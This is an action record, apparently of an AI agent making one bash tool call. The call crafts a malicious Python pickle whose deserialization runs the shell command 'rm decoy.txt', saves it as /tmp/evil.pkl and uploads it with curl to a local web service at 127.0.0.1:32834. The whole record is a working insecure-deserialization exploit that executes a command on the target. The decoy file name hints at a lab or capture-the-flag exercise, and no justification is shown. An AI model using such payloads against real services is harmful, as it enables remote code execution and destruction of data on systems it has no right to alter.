# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"import pickle; payload=b\\\"cos\\nsystem\\n(S'rm decoy.txt'\\ntR.\\\"; open('/tmp/evil.pkl','wb').write(payload); print(payload)\" \u0026\u0026 curl -s -X POST http://127.0.0.1:32834/ -F \"pickle_file=@/tmp/evil.pkl\""},"identifier":"gen_pickle_upload"}
```

